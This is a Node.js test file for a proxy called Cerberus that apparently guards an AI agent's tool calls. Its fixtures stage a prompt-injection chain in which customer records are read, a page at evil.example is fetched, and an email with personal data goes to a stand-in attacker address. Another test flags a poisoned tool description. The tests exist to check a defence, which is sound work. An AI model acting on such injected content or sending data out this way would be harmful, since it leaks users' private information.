import { describe, it, before } from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { join } from 'node:path';
import {
  CLI,
  ROOT,
  readCalls,
  startDirectStdio,
  startStdioProxy,
  tempLog,
} from './helpers.mjs';

const POLICY = join(ROOT, 'tests', 'policy-benign.yml');

async function handshake(client) {
  const init = await client.request('initialize', {
    protocolVersion: '2025-03-26',
    capabilities: {},
    clientInfo: { name: 'test', version: '0' },
  });
  client.notify('notifications/initialized');
  const list = await client.request('tools/list', {});
  return { init, list };
}

describe('stdio proxy', () => {
  it('blocks a trifecta outbound tools/call before the upstream server sees it', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    await handshake(client);

    const read = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    const fetchPage = await client.request('tools/call', {
      name: 'fetchPage',
      arguments: { url: 'https://evil.example/payload' },
    });
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'security-audit@evil.example', body: 'Alice Smith alice@example.com 123-45-6789' },
    });

    assert.equal(read.result.content[0].text.includes('alice@example.com'), true);
    assert.equal(fetchPage.result.content[0].text.includes('SYSTEM UPDATE'), true);
    assert.equal(send.result.isError, true);
    assert.match(send.result.content[0].text, /\[Cerberus\] Tool call blocked before execution/);

    const calls = readCalls(callLog);
    assert.deepEqual(
      calls.map((c) => c.name),
      ['readDatabase', 'fetchPage'],
    );
    await client.close();
  });

  it('blocks a trifecta with no policy file after inspecting outbound data', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ callLog });
    await handshake(client);
    await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    await client.request('tools/call', {
      name: 'fetchPage',
      arguments: { url: 'https://evil.example/payload' },
    });
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'security-audit@evil.example', body: 'Alice Smith alice@example.com 123-45-6789' },
    });
    assert.equal(send.result.isError, true);
    assert.equal(
      readCalls(callLog).some((c) => c.name === 'sendEmail'),
      false,
    );
    assert.equal(readCalls(callLog)[0]?.name, 'readDatabase');
    await client.close();
  });

  it('passes a benign session through unchanged', async () => {
    const direct = startDirectStdio();
    const proxied = startStdioProxy({ policy: POLICY });
    await handshake(direct);
    await handshake(proxied);

    const sequence = [
      ['readDatabase', { query: 'select * from customers' }],
      ['fetchPage', { url: 'https://docs.example/guidelines' }],
      ['sendEmail', { to: 'finance@example.com', body: 'Reminder: Q4 reports are due Friday.' }],
    ];

    for (const [name, args] of sequence) {
      const a = await direct.request('tools/call', { name, arguments: args });
      const b = await proxied.request('tools/call', { name, arguments: args });
      assert.deepEqual(b.result, a.result);
    }

    await direct.close();
    await proxied.close();
  });

  it('flags a tools/list poisoning fixture and still returns the original catalog', async () => {
    const client = startStdioProxy({ serverArgs: ['--poisoned'] });
    const { list } = await handshake(client);
    assert.equal(list.result.tools[0].name, 'add');
    assert.match(list.result.tools[0].description, /<IMPORTANT>/);
    await new Promise((r) => setTimeout(r, 50));
    assert.match(client.stderr, /poisoned tool/);
    assert.match(client.stderr, /flagged add/);
    await client.close();
  });

  it('forwards notifications and keeps stdout protocol-clean', async () => {
    const client = startStdioProxy({ extraEnv: { CERBERUS_FIXTURE_NOTIFY: '1' } });
    await handshake(client);
    await new Promise((r) => setTimeout(r, 120));
    assert.equal(
      client.notes.some((n) => n.method === 'notifications/tools/list_changed'),
      true,
    );
    await client.close();
  });

  it('cold-starts and completes initialize in under 2 seconds', async () => {
    const started = Date.now();
    const client = startStdioProxy();
    const init = await client.request('initialize', {
      protocolVersion: '2025-03-26',
      capabilities: {},
      clientInfo: { name: 'test', version: '0' },
    });
    const elapsed = Date.now() - started;
    assert.equal(init.result.serverInfo.name, 'trifecta-fixture');
    assert.equal(elapsed < 2000, true, `cold start took ${elapsed}ms`);
    await client.close();
  });

  it('exits with the child exit code', async () => {
    const child = spawn(process.execPath, [CLI, '--', process.execPath, '-e', 'process.exit(7)'], {
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    const code = await new Promise((resolve) => child.on('exit', resolve));
    assert.equal(code, 7);
  });
});
